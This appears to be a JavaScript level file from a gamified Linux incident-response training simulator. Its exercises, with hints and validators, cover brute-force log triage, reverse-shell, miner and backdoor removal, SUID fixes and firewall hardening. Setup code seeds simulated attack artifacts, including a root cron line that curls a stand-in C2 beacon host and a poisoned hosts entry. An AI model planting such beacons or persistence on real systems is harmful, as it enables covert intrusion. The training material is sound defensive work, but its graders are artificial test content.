export const world5Levels = [
  {
    id: 20,
    worldId: 5,
    title: 'SSH Brute Force Investigation',
    subtitle: 'Analyzing /var/log/auth.log and blocking attacker IPs',
    xpReward: 420,
    learningObjectives: [
      'Hunt failed SSH login attempts in `/var/log/auth.log` and `lastb`',
      'Identify the top attacking source IP using `grep | awk | sort | uniq -c`',
      'Block the attacker IP using `ufw deny` or `iptables`',
    ],
    theory:
      'Brute-force attacks leave hundreds of `Failed password` entries in `/var/log/auth.log`. As a SOC Analyst, extract the attacker IP, document the IOC, and drop traffic from that IP at the host firewall.',
    practicalScenario:
      'SOC Alert #201: Spike in SSH authentication failures. Investigate `/var/log/auth.log`, identify the attacking IP (`45.155.205.99`), and block it.',
    commandChallenges: ['grep "Failed password" /var/log/auth.log', 'lastb', 'sudo ufw deny from 45.155.205.99'],
    socAlerts: [
      {
        id: 'SOC-201',
        title: 'SSH Brute-Force Campaign Detected',
        severity: 'HIGH',
        sourceIp: '45.155.205.99',
        mitre: 'T1110 - Brute Force',
        description: 'Multiple failed SSH password attempts targeting root and admin accounts.',
        checkResolved: (s) =>
          s.network.blockedIps.includes('45.155.205.99') ||
          s.network.ufw.rules.some((r) => r.action === 'DENY' && r.from === '45.155.205.99'),
      },
    ],
    setup(sim) {
      for (let i = 0; i < 6; i++) {
        sim.logging.log('auth', `Failed password for invalid user admin from 45.155.205.99 port ${44000 + i} ssh2`, {
          unit: 'sshd',
          level: 'warning',
          pid: 2100 + i,
        })
      }
      sim.logging.log('auth', 'Failed password for root from 45.155.205.99 port 44010 ssh2', {
        unit: 'sshd',
        level: 'warning',
        pid: 2110,
      })
    },
    guidedMissions: [
      {
        id: 'w5-20-g1',
        text: 'Extract failed login lines from `/var/log/auth.log` to `/home/analyst/ssh_failed.log`',
        hint: 'Run `grep "Failed password" /var/log/auth.log > ~/ssh_failed.log`.',
        validate: (s) =>
          s.vfs.exists('/home/analyst/ssh_failed.log') &&
          s.vfs.readFile('/home/analyst/ssh_failed.log', { bypassPerms: true }).includes('45.155.205.99'),
      },
    ],
    independentMissions: [
      {
        id: 'w5-20-i1',
        text: 'Block attacker IP `45.155.205.99` using `ufw` or `iptables`',
        hint: 'Run `sudo ufw deny from 45.155.205.99` or `sudo iptables -A INPUT -s 45.155.205.99 -j DROP`.',
        validate: (s) =>
          s.network.blockedIps.includes('45.155.205.99') ||
          s.network.ufw.rules.some((r) => r.action === 'DENY' && r.from === '45.155.205.99'),
      },
    ],
    finalAssessment: {
      summary: 'Document the attacker IP in `/home/analyst/ioc_ip.txt`.',
      tasks: [
        {
          id: 'w5-20-a1',
          text: 'Write `45.155.205.99` to `~/ioc_ip.txt`',
          hint: 'Run `echo 45.155.205.99 > ~/ioc_ip.txt`.',
          validate: (s) =>
            s.vfs.exists('/home/analyst/ioc_ip.txt') &&
            s.vfs.readFile('/home/analyst/ioc_ip.txt', { bypassPerms: true }).trim() === '45.155.205.99',
        },
      ],
    },
  },
  {
    id: 21,
    worldId: 5,
    title: 'Reverse Shell Containment',
    subtitle: 'Hunting malicious network listeners and binary payloads',
    xpReward: 440,
    learningObjectives: [
      'Detect suspicious outbound/listening sockets with `ss -tulnp`',
      'Compute cryptographic hashes (`sha256sum`) of suspected malware',
      'Kill the malicious process and delete the dropped binary',
    ],
    theory:
      'Attackers often drop binaries in `/tmp` or `/dev/shm` because those directories are world-writable. Always hash suspicious binaries (`sha256sum`) for threat intel before deleting them, and kill the running PID.',
    practicalScenario:
      'SOC Alert #212: Suspicious binary `/tmp/.kworker_rev` is listening on port `31337`. Hash it to `~/malware_hash.txt`, kill the process, and delete `/tmp/.kworker_rev`.',
    commandChallenges: ['ss -tulnp', 'sha256sum /tmp/.kworker_rev', 'sudo kill -9 <PID>', 'sudo rm /tmp/.kworker_rev'],
    socAlerts: [
      {
        id: 'SOC-212',
        title: 'Unauthorized Listener on Port 31337',
        severity: 'CRITICAL',
        mitre: 'T1059.004 - Unix Shell',
        description: 'Hidden binary `/tmp/.kworker_rev` bound to TCP 31337.',
        checkResolved: (s) =>
          s.processes.findByPattern('kworker_rev').length === 0 && !s.vfs.exists('/tmp/.kworker_rev'),
      },
    ],
    setup(sim) {
      sim.vfs.writeFile('/tmp/.kworker_rev', '#!/bin/sh\n# MALICIOUS_REVERSE_SHELL_PAYLOAD\n', {
        owner: 'www-data',
        group: 'www-data',
        mode: 0o755,
        bypassPerms: true,
      })
      sim.processes.spawn({
        user: 'www-data',
        command: '/tmp/.kworker_rev',
        port: 31337,
        protocol: 'tcp',
        malicious: true,
      })
    },
    guidedMissions: [
      {
        id: 'w5-21-g1',
        text: 'Record the `sha256sum` of `/tmp/.kworker_rev` into `/home/analyst/malware_hash.txt`',
        hint: 'Run `sha256sum /tmp/.kworker_rev > ~/malware_hash.txt`.',
        validate: (s) =>
          s.vfs.exists('/home/analyst/malware_hash.txt') &&
          s.vfs.readFile('/home/analyst/malware_hash.txt', { bypassPerms: true }).includes('.kworker_rev'),
      },
    ],
    independentMissions: [
      {
        id: 'w5-21-i1',
        text: 'Terminate the `/tmp/.kworker_rev` process',
        hint: 'Run `sudo pkill -9 kworker_rev` or `sudo kill -9 <PID>`.',
        validate: (s) => s.processes.findByPattern('kworker_rev').length === 0,
      },
    ],
    finalAssessment: {
      summary: 'Delete `/tmp/.kworker_rev` from disk so it cannot be relaunched.',
      tasks: [
        {
          id: 'w5-21-a1',
          text: 'Remove `/tmp/.kworker_rev`',
          hint: 'Run `sudo rm /tmp/.kworker_rev`.',
          validate: (s) => !s.vfs.exists('/tmp/.kworker_rev'),
        },
      ],
    },
  },
  {
    id: 22,
    worldId: 5,
    title: 'Persistence Mechanism Hunt',
    subtitle: 'Eradicating rogue cronjobs and backdoor user accounts',
    xpReward: 460,
    learningObjectives: [
      'Audit `/etc/cron.d/` and `/etc/passwd` for persistence',
      'Lock or remove unauthorized backdoor user accounts',
      'Remove malicious scheduled tasks',
    ],
    theory:
      'Killing a malicious process is useless if persistence re-spawns it. Common Linux persistence vectors include `/etc/cron.d/*` jobs and rogue UID/shell accounts in `/etc/passwd`.',
    practicalScenario:
      'SOC Alert #224: An intruder created a backdoor user `svc_ghost` and a persistence cronjob `/etc/cron.d/ghost_sync`. Eradicate both.',
    commandChallenges: ['cat /etc/passwd', 'ls -la /etc/cron.d', 'sudo userdel -r svc_ghost', 'sudo rm /etc/cron.d/ghost_sync'],
    socAlerts: [
      {
        id: 'SOC-224',
        title: 'Persistence Backdoor Account & Cronjob',
        severity: 'CRITICAL',
        mitre: 'T1053.003 - Cron / T1136 - Create Account',
        description: 'Unauthorized user `svc_ghost` and `/etc/cron.d/ghost_sync` detected.',
        checkResolved: (s) =>
          (!s.users.getUser('svc_ghost') || s.users.getUser('svc_ghost').locked) &&
          !s.vfs.exists('/etc/cron.d/ghost_sync'),
      },
    ],
    setup(sim) {
      sim.users.useradd('svc_ghost', { createHome: true, shell: '/bin/bash', groups: ['sudo'], actor: { uid: 0 } })
      sim.vfs.writeFile('/etc/cron.d/ghost_sync', '* * * * * root curl http://malicious-c2.bad/beacon\n', {
        bypassPerms: true,
      })
    },
    guidedMissions: [
      {
        id: 'w5-22-g1',
        text: 'Remove the malicious cronjob `/etc/cron.d/ghost_sync`',
        hint: 'Run `sudo rm /etc/cron.d/ghost_sync`.',
        validate: (s) => !s.vfs.exists('/etc/cron.d/ghost_sync'),
      },
    ],
    independentMissions: [
      {
        id: 'w5-22-i1',
        text: 'Delete or lock the `svc_ghost` backdoor account',
        hint: 'Run `sudo userdel -r svc_ghost` (or `sudo usermod -L svc_ghost`).',
        validate: (s) => !s.users.getUser('svc_ghost') || s.users.getUser('svc_ghost').locked === true,
      },
    ],
    finalAssessment: {
      summary: 'Confirm `/etc/passwd` no longer has an active `svc_ghost` shell or save `CLEAN` to `~/persistence_audit.txt`.',
      tasks: [
        {
          id: 'w5-22-a1',
          text: 'Write `CLEAN` to `~/persistence_audit.txt`',
          hint: 'Run `echo CLEAN > ~/persistence_audit.txt`.',
          validate: (s) =>
            s.vfs.exists('/home/analyst/persistence_audit.txt') &&
            s.vfs.readFile('/home/analyst/persistence_audit.txt', { bypassPerms: true }).trim() === 'CLEAN',
        },
      ],
    },
  },
  {
    id: 23,
    worldId: 5,
    title: 'Privilege Escalation Audit',
    subtitle: 'Finding and remediating dangerous SUID binaries and world-writable files',
    xpReward: 480,
    learningObjectives: [
      'Hunt SUID binaries with `find / -perm /4000`',
      'Strip dangerous SUID bits (`chmod u-s` or `chmod 755`)',
      'Secure world-writable `/etc/shadow` or config files',
    ],
    theory:
      'SUID (`4000`) lets any user execute a binary as its owner (often `root`). Attackers abuse unexpected SUID binaries (like SUID `find` or `bash`) to escalate to root. Audit with `find /usr -perm /4000`.',
    practicalScenario:
      'SOC Alert #235: `/usr/local/bin/backup_tool` has an unauthorized SUID bit (`4755`) and `/etc/cron.d/backup.conf` is world-writable (`777`). Remediate both.',
    commandChallenges: ['find /usr -perm /4000', 'sudo chmod 755 /usr/local/bin/backup_tool', 'sudo chmod 644 /etc/cron.d/backup.conf'],
    socAlerts: [
      {
        id: 'SOC-235',
        title: 'Dangerous SUID Binary & World-Writable Config',
        severity: 'HIGH',
        mitre: 'T1548.001 - Setuid and Setgid',
        description: 'SUID bit set on `/usr/local/bin/backup_tool` (4755).',
        checkResolved: (s) =>
          (s.vfs.stat('/usr/local/bin/backup_tool').mode & 0o4000) === 0 &&
          s.vfs.stat('/etc/cron.d/backup.conf').mode === 0o644,
      },
    ],
    setup(sim) {
      sim.vfs.writeFile('/usr/local/bin/backup_tool', '#!/bin/sh\ntar -czf /tmp/b.tgz /etc\n', {
        owner: 'root',
        group: 'root',
        mode: 0o4755,
        bypassPerms: true,
      })
      sim.vfs.writeFile('/etc/cron.d/backup.conf', 'TARGET=/var/backups\n', {
        owner: 'root',
        group: 'root',
        mode: 0o777,
        bypassPerms: true,
      })
    },
    guidedMissions: [
      {
        id: 'w5-23-g1',
        text: 'Log all SUID binaries under `/usr` into `/home/analyst/suid_audit.txt`',
        hint: 'Run `find /usr -perm /4000 > ~/suid_audit.txt`.',
        validate: (s) =>
          s.vfs.exists('/home/analyst/suid_audit.txt') &&
          s.vfs.readFile('/home/analyst/suid_audit.txt', { bypassPerms: true }).includes('backup_tool'),
      },
    ],
    independentMissions: [
      {
        id: 'w5-23-i1',
        text: 'Remove the SUID bit from `/usr/local/bin/backup_tool` (set mode `755`)',
        hint: 'Run `sudo chmod 755 /usr/local/bin/backup_tool`.',
        validate: (s) => (s.vfs.stat('/usr/local/bin/backup_tool').mode & 0o4000) === 0,
      },
    ],
    finalAssessment: {
      summary: 'Restrict `/etc/cron.d/backup.conf` to mode `644`.',
      tasks: [
        {
          id: 'w5-23-a1',
          text: 'Set `/etc/cron.d/backup.conf` permissions to `644`',
          hint: 'Run `sudo chmod 644 /etc/cron.d/backup.conf`.',
          validate: (s) => s.vfs.stat('/etc/cron.d/backup.conf').mode === 0o644,
        },
      ],
    },
  },
  {
    id: 24,
    worldId: 5,
    title: 'Web Intrusion & Exfiltration Triage',
    subtitle: 'Investigating Nginx access logs and staging directories',
    xpReward: 500,
    learningObjectives: [
      'Analyze `/var/log/nginx/access.log` for suspicious `POST` or `/shell.php` requests',
      'Remove staged exfiltration archives',
      'Block the attacker C2 IP at the firewall',
    ],
    theory:
      'Web compromises often show up in `/var/log/nginx/access.log` with HTTP 200 requests to unusual paths like `/uploads/cmd.php` followed by `tar` staging in `/tmp`.',
    practicalScenario:
      'SOC Alert #248: Web server compromised by `198.51.100.77`. Inspect `/var/log/nginx/access.log`, delete `/tmp/exfil_db.sql`, and block `198.51.100.77`.',
    commandChallenges: ['cat /var/log/nginx/access.log', 'sudo rm /tmp/exfil_db.sql', 'sudo ufw deny from 198.51.100.77'],
    socAlerts: [
      {
        id: 'SOC-248',
        title: 'Web Shell & Database Exfiltration Staging',
        severity: 'CRITICAL',
        sourceIp: '198.51.100.77',
        mitre: 'T1505.003 - Web Shell',
        description: 'Suspicious POST to /uploads/cmd.php and /tmp/exfil_db.sql staged.',
        checkResolved: (s) =>
          !s.vfs.exists('/tmp/exfil_db.sql') &&
          (s.network.blockedIps.includes('198.51.100.77') ||
            s.network.ufw.rules.some((r) => r.action === 'DENY' && r.from === '198.51.100.77')),
      },
    ],
    setup(sim) {
      sim.logging.log('nginx-access', '10.10.20.15 - - "GET /index.html HTTP/1.1" 200 1024', { raw: true })
      sim.logging.log('nginx-access', '198.51.100.77 - - "POST /uploads/cmd.php HTTP/1.1" 200 512', { raw: true })
      sim.vfs.writeFile('/tmp/exfil_db.sql', 'CREATE TABLE users (id INT, pass_hash TEXT);\n', { bypassPerms: true })
    },
    guidedMissions: [
      {
        id: 'w5-24-g1',
        text: 'Save the suspicious `cmd.php` log line to `/home/analyst/webshell_ioc.log`',
        hint: 'Run `grep cmd.php /var/log/nginx/access.log > ~/webshell_ioc.log`.',
        validate: (s) =>
          s.vfs.exists('/home/analyst/webshell_ioc.log') &&
          s.vfs.readFile('/home/analyst/webshell_ioc.log', { bypassPerms: true }).includes('198.51.100.77'),
      },
    ],
    independentMissions: [
      {
        id: 'w5-24-i1',
        text: 'Delete staged exfiltration file `/tmp/exfil_db.sql`',
        hint: 'Run `sudo rm /tmp/exfil_db.sql`.',
        validate: (s) => !s.vfs.exists('/tmp/exfil_db.sql'),
      },
    ],
    finalAssessment: {
      summary: 'Block `198.51.100.77` in UFW or iptables.',
      tasks: [
        {
          id: 'w5-24-a1',
          text: 'Block `198.51.100.77` at the firewall',
          hint: 'Run `sudo ufw deny from 198.51.100.77`.',
          validate: (s) =>
            s.network.blockedIps.includes('198.51.100.77') ||
            s.network.ufw.rules.some((r) => r.action === 'DENY' && r.from === '198.51.100.77'),
        },
      ],
    },
  },
]

export const world6Levels = [
  {
    id: 25,
    worldId: 6,
    title: 'Zero-Trust Baseline Hardening',
    subtitle: 'Installing security tooling and enforcing firewall defaults',
    xpReward: 550,
    learningObjectives: [
      'Install `fail2ban` and `auditd` security packages',
      'Enable UFW with SSH/HTTPS allowed',
      'Verify security daemons are active',
    ],
    theory:
      'Defense-in-depth combines host firewalls (`ufw`), intrusion prevention (`fail2ban`), and kernel/syscall auditing (`auditd`).',
    practicalScenario:
      'Harden a fresh production node by installing `fail2ban` and `auditd`, starting both services, and enabling UFW with `22/tcp` and `443/tcp`.',
    commandChallenges: ['sudo apt install fail2ban auditd', 'sudo systemctl start fail2ban', 'sudo ufw enable'],
    setup() {},
    guidedMissions: [
      {
        id: 'w6-25-g1',
        text: 'Install `fail2ban` and `auditd`',
        hint: 'Run `sudo apt install fail2ban auditd`.',
        validate: (s) => s.packages.isInstalled('fail2ban') && s.packages.isInstalled('auditd'),
      },
    ],
    independentMissions: [
      {
        id: 'w6-25-i1',
        text: 'Start both `fail2ban` and `auditd` services',
        hint: 'Run `sudo systemctl start fail2ban && sudo systemctl start auditd`.',
        validate: (s) =>
          s.services.getUnit('fail2ban')?.active === 'active' &&
          s.services.getUnit('auditd')?.active === 'active',
      },
    ],
    finalAssessment: {
      summary: 'Enable UFW with `22/tcp` and `443/tcp` allowed.',
      tasks: [
        {
          id: 'w6-25-a1',
          text: 'Enable UFW and allow `22/tcp` and `443/tcp`',
          hint: 'Run `sudo ufw allow 22/tcp && sudo ufw allow 443/tcp && sudo ufw enable`.',
          validate: (s) =>
            s.network.ufw.enabled &&
            s.network.ufw.rules.some((r) => r.port === '22' && r.action === 'ALLOW') &&
            s.network.ufw.rules.some((r) => r.port === '443' && r.action === 'ALLOW'),
        },
      ],
    },
  },
  {
    id: 26,
    worldId: 6,
    title: 'Crypto-Miner Outbreak Response',
    subtitle: 'Mitigating high-CPU malware and C2 DNS hijacking',
    xpReward: 600,
    learningObjectives: [
      'Identify high-CPU malicious processes via `top` / `ps aux`',
      'Clean poisoned `/etc/hosts` C2 redirections',
      'Kill and purge the miner binary',
    ],
    theory:
      'Cryptojacking malware saturates CPU and often modifies `/etc/hosts` or cron to maintain C2 communication. Eradicate both the running process and its disk artifacts.',
    practicalScenario:
      'SOC Alert #260: `xmrig-hidden` is consuming 96% CPU on `lq-server-01` and `/etc/hosts` has a `malicious-c2.bad` entry. Clean everything.',
    commandChallenges: ['top', 'sudo pkill -9 xmrig', 'sudo rm /var/tmp/.xmrig-hidden'],
    socAlerts: [
      {
        id: 'SOC-260',
        title: 'Cryptojacking Process & C2 Hosts Entry',
        severity: 'CRITICAL',
        mitre: 'T1496 - Resource Hijacking',
        description: 'Process `xmrig-hidden` consuming 96% CPU.',
        checkResolved: (s) =>
          s.processes.findByPattern('xmrig').length === 0 &&
          !s.vfs.exists('/var/tmp/.xmrig-hidden') &&
          !s.vfs.readFile('/etc/hosts', { bypassPerms: true }).includes('malicious-c2.bad'),
      },
    ],
    setup(sim) {
      sim.vfs.mkdir('/var/tmp', { recursive: true, bypassPerms: true })
      sim.vfs.writeFile('/var/tmp/.xmrig-hidden', 'ELF_MINER_SIM', { mode: 0o755, bypassPerms: true })
      sim.processes.spawn({
        user: 'www-data',
        command: '/var/tmp/.xmrig-hidden',
        cpu: 96.2,
        mem: 18.4,
        state: 'R',
        malicious: true,
      })
      sim.vfs.writeFile('/etc/hosts', '127.0.0.1\tlocalhost\n185.220.101.42\tmalicious-c2.bad\n', { bypassPerms: true })
    },
    guidedMissions: [
      {
        id: 'w6-26-g1',
        text: 'Kill the `xmrig-hidden` process',
        hint: 'Run `sudo pkill -9 xmrig`.',
        validate: (s) => s.processes.findByPattern('xmrig').length === 0,
      },
    ],
    independentMissions: [
      {
        id: 'w6-26-i1',
        text: 'Delete `/var/tmp/.xmrig-hidden`',
        hint: 'Run `sudo rm /var/tmp/.xmrig-hidden`.',
        validate: (s) => !s.vfs.exists('/var/tmp/.xmrig-hidden'),
      },
    ],
    finalAssessment: {
      summary: 'Remove `malicious-c2.bad` from `/etc/hosts`.',
      tasks: [
        {
          id: 'w6-26-a1',
          text: 'Purge `malicious-c2.bad` from `/etc/hosts`',
          hint: 'Run `grep -v malicious-c2.bad /etc/hosts | sudo tee /etc/hosts`.',
          validate: (s) => !s.vfs.readFile('/etc/hosts', { bypassPerms: true }).includes('malicious-c2.bad'),
        },
      ],
    },
  },
  {
    id: 27,
    worldId: 6,
    title: 'Supply Chain & Binary Integrity',
    subtitle: 'Verifying checksums and removing trojanized scripts',
    xpReward: 650,
    learningObjectives: [
      'Verify file integrity using `sha256sum`',
      'Quarantine tampered scripts and restore clean versions',
    ],
    theory:
      'Comparing `sha256sum` against a known-good manifest detects supply-chain tampering immediately.',
    practicalScenario:
      'SOC Alert #271: `/opt/scripts/healthcheck.sh` was tampered with (`MALWARE_BEACON` injected). Remove the injected line and save the clean hash to `~/clean_hash.txt`.',
    commandChallenges: ['cat /opt/scripts/healthcheck.sh', 'sha256sum /opt/scripts/healthcheck.sh'],
    socAlerts: [
      {
        id: 'SOC-271',
        title: 'Tampered Automation Script Detected',
        severity: 'HIGH',
        mitre: 'T1554 - Compromise Host Software Binary',
        description: 'Injected `MALWARE_BEACON` found in `/opt/scripts/healthcheck.sh`.',
        checkResolved: (s) =>
          !s.vfs.readFile('/opt/scripts/healthcheck.sh', { bypassPerms: true }).includes('MALWARE_BEACON'),
      },
    ],
    setup(sim) {
      sim.vfs.mkdir('/opt/scripts', { recursive: true, bypassPerms: true })
      sim.vfs.writeFile(
        '/opt/scripts/healthcheck.sh',
        '#!/bin/bash\necho "OK"\nMALWARE_BEACON=185.220.101.42\n',
        { mode: 0o755, bypassPerms: true }
      )
    },
    guidedMissions: [
      {
        id: 'w6-27-g1',
        text: 'Remove the `MALWARE_BEACON` line from `/opt/scripts/healthcheck.sh`',
        hint: 'Run `grep -v MALWARE_BEACON /opt/scripts/healthcheck.sh | sudo tee /opt/scripts/healthcheck.sh`.',
        validate: (s) =>
          !s.vfs.readFile('/opt/scripts/healthcheck.sh', { bypassPerms: true }).includes('MALWARE_BEACON'),
      },
    ],
    independentMissions: [
      {
        id: 'w6-27-i1',
        text: 'Compute the new `sha256sum` of `/opt/scripts/healthcheck.sh` into `~/clean_hash.txt`',
        hint: 'Run `sha256sum /opt/scripts/healthcheck.sh > ~/clean_hash.txt`.',
        validate: (s) =>
          s.vfs.exists('/home/analyst/clean_hash.txt') &&
          s.vfs.readFile('/home/analyst/clean_hash.txt', { bypassPerms: true }).includes('healthcheck.sh'),
      },
    ],
    finalAssessment: {
      summary: 'Ensure `/opt/scripts/healthcheck.sh` remains executable (`755`).',
      tasks: [
        {
          id: 'w6-27-a1',
          text: 'Verify `/opt/scripts/healthcheck.sh` has mode `755`',
          hint: 'Run `sudo chmod 755 /opt/scripts/healthcheck.sh`.',
          validate: (s) => s.vfs.stat('/opt/scripts/healthcheck.sh').mode === 0o755,
        },
      ],
    },
  },
  {
    id: 28,
    worldId: 6,
    title: 'Multi-Vector Incident Triage',
    subtitle: 'Coordinating log forensics, service recovery, and containment',
    xpReward: 700,
    learningObjectives: [
      'Triage simultaneous network, service, and security incidents',
      'Contain attacker C2 while restoring customer-facing Nginx',
    ],
    theory:
      'Under an active multi-vector incident, stabilize containment first (kill rogue listener, block attacker IP), then restore production services (`nginx`) and verify health.',
    practicalScenario:
      'SOC Alert #280: Attacker `203.0.113.66` crashed `nginx` with a bad config, opened a backdoor on port `5555`, and left `/etc/cron.d/pwn`. Contain and recover!',
    commandChallenges: ['ss -tulnp', 'sudo kill -9 <PID>', 'sudo ufw deny from 203.0.113.66', 'sudo systemctl restart nginx'],
    socAlerts: [
      {
        id: 'SOC-280',
        title: 'Multi-Vector Production Breach',
        severity: 'CRITICAL',
        sourceIp: '203.0.113.66',
        mitre: 'TA0040 - Impact',
        description: 'Backdoor on 5555, persistence cron `/etc/cron.d/pwn`, and Nginx outage.',
        checkResolved: (s) =>
          !s.network.getSockets().some((sock) => sock.port === 5555) &&
          !s.vfs.exists('/etc/cron.d/pwn') &&
          (s.network.blockedIps.includes('203.0.113.66') ||
            s.network.ufw.rules.some((r) => r.action === 'DENY' && r.from === '203.0.113.66')),
      },
    ],
    setup(sim) {
      sim.packages.install('nginx')
      sim.vfs.writeFile('/etc/nginx/nginx.conf', 'SYNTAX_ERROR\n', { bypassPerms: true })
      sim.processes.spawn({ user: 'root', command: '/tmp/.pwn_shell', port: 5555, protocol: 'tcp', malicious: true })
      sim.vfs.writeFile('/etc/cron.d/pwn', '* * * * * root /tmp/.pwn_shell\n', { bypassPerms: true })
    },
    guidedMissions: [
      {
        id: 'w6-28-g1',
        text: 'Kill the backdoor on port `5555` and delete `/etc/cron.d/pwn`',
        hint: 'Run `sudo pkill -9 pwn_shell && sudo rm /etc/cron.d/pwn`.',
        validate: (s) =>
          !s.network.getSockets().some((sock) => sock.port === 5555) && !s.vfs.exists('/etc/cron.d/pwn'),
      },
    ],
    independentMissions: [
      {
        id: 'w6-28-i1',
        text: 'Block `203.0.113.66` at the firewall',
        hint: 'Run `sudo ufw deny from 203.0.113.66`.',
        validate: (s) =>
          s.network.blockedIps.includes('203.0.113.66') ||
          s.network.ufw.rules.some((r) => r.action === 'DENY' && r.from === '203.0.113.66'),
      },
    ],
    finalAssessment: {
      summary: 'Fix `/etc/nginx/nginx.conf` and start `nginx`.',
      tasks: [
        {
          id: 'w6-28-a1',
          text: 'Repair `/etc/nginx/nginx.conf` and bring `nginx` active',
          hint: 'Run `echo "events {}" | sudo tee /etc/nginx/nginx.conf && sudo systemctl start nginx`.',
          validate: (s) => s.services.getUnit('nginx')?.active === 'active',
        },
      ],
    },
  },
  {
    id: 29,
    worldId: 6,
    title: 'Final Boss: Incident Commander',
    subtitle: 'Full-spectrum infrastructure & SOC mastery certification',
    xpReward: 1000,
    learningObjectives: [
      'Execute end-to-end forensic investigation, containment, and recovery',
      'Certify production readiness across filesystem, users, services, and firewall',
    ],
    theory:
      'Welcome to the final certification. You have full command of the Linux kernel interface, systemd, networking, and SOC defense. Leave no IOC behind.',
    practicalScenario:
      'CRITICAL INCIDENT #299: Node `lq-server-01` suffered a full-spectrum breach. Restore `eth0`, lock rogue user `apt_backdoor`, kill `/tmp/.c2_agent`, block `192.0.2.250`, start `nginx`, enable `ufw` (allowing `22/tcp` & `80/tcp`), and sign `/home/analyst/CERTIFIED.txt`.',
    commandChallenges: ['ip addr', 'ss -tulnp', 'cat /etc/passwd', 'sudo systemctl start nginx', 'sudo ufw enable'],
    socAlerts: [
      {
        id: 'SOC-299',
        title: 'Full-Spectrum Breach — Command Level',
        severity: 'CRITICAL',
        sourceIp: '192.0.2.250',
        mitre: 'TA0001-TA0040',
        description: 'Rogue user `apt_backdoor`, C2 agent on 8443, `eth0` down, `nginx` down.',
        checkResolved: (s) =>
          (!s.users.getUser('apt_backdoor') || s.users.getUser('apt_backdoor').locked) &&
          s.processes.findByPattern('c2_agent').length === 0 &&
          (s.network.blockedIps.includes('192.0.2.250') ||
            s.network.ufw.rules.some((r) => r.action === 'DENY' && r.from === '192.0.2.250')),
      },
    ],
    setup(sim) {
      sim.packages.install('nginx')
      sim.network.setInterfaceState('eth0', 'DOWN')
      sim.users.useradd('apt_backdoor', { shell: '/bin/bash', groups: ['sudo'], actor: { uid: 0 } })
      sim.processes.spawn({ user: 'root', command: '/tmp/.c2_agent', port: 8443, protocol: 'tcp', malicious: true })
    },
    guidedMissions: [
      {
        id: 'w6-29-g1',
        text: 'Bring `eth0` UP and start `nginx`',
        hint: 'Run `sudo ip link set eth0 up && sudo systemctl start nginx`.',
        validate: (s) =>
          s.network.getInterfaces().find((i) => i.name === 'eth0')?.state === 'UP' &&
          s.services.getUnit('nginx')?.active === 'active',
      },
      {
        id: 'w6-29-g2',
        text: 'Kill `/tmp/.c2_agent` and delete/lock user `apt_backdoor`',
        hint: 'Run `sudo pkill -9 c2_agent && sudo userdel apt_backdoor`.',
        validate: (s) =>
          s.processes.findByPattern('c2_agent').length === 0 &&
          (!s.users.getUser('apt_backdoor') || s.users.getUser('apt_backdoor').locked === true),
      },
    ],
    independentMissions: [
      {
        id: 'w6-29-i1',
        text: 'Enable UFW with `22/tcp`, `80/tcp` allowed and `192.0.2.250` denied',
        hint: 'Run `sudo ufw allow 22/tcp && sudo ufw allow 80/tcp && sudo ufw deny from 192.0.2.250 && sudo ufw enable`.',
        validate: (s) =>
          s.network.ufw.enabled &&
          s.network.ufw.rules.some((r) => r.port === '22' && r.action === 'ALLOW') &&
          s.network.ufw.rules.some((r) => r.port === '80' && r.action === 'ALLOW') &&
          (s.network.blockedIps.includes('192.0.2.250') ||
            s.network.ufw.rules.some((r) => r.action === 'DENY' && r.from === '192.0.2.250')),
      },
    ],
    finalAssessment: {
      summary: 'Sign your graduation certificate at `/home/analyst/CERTIFIED.txt` with `COMMANDER`.',
      tasks: [
        {
          id: 'w6-29-a1',
          text: 'Write `COMMANDER` to `~/CERTIFIED.txt`',
          hint: 'Run `echo COMMANDER > ~/CERTIFIED.txt`.',
          validate: (s) =>
            s.vfs.exists('/home/analyst/CERTIFIED.txt') &&
            s.vfs.readFile('/home/analyst/CERTIFIED.txt', { bypassPerms: true }).trim() === 'COMMANDER',
        },
      ],
    },
  },
]
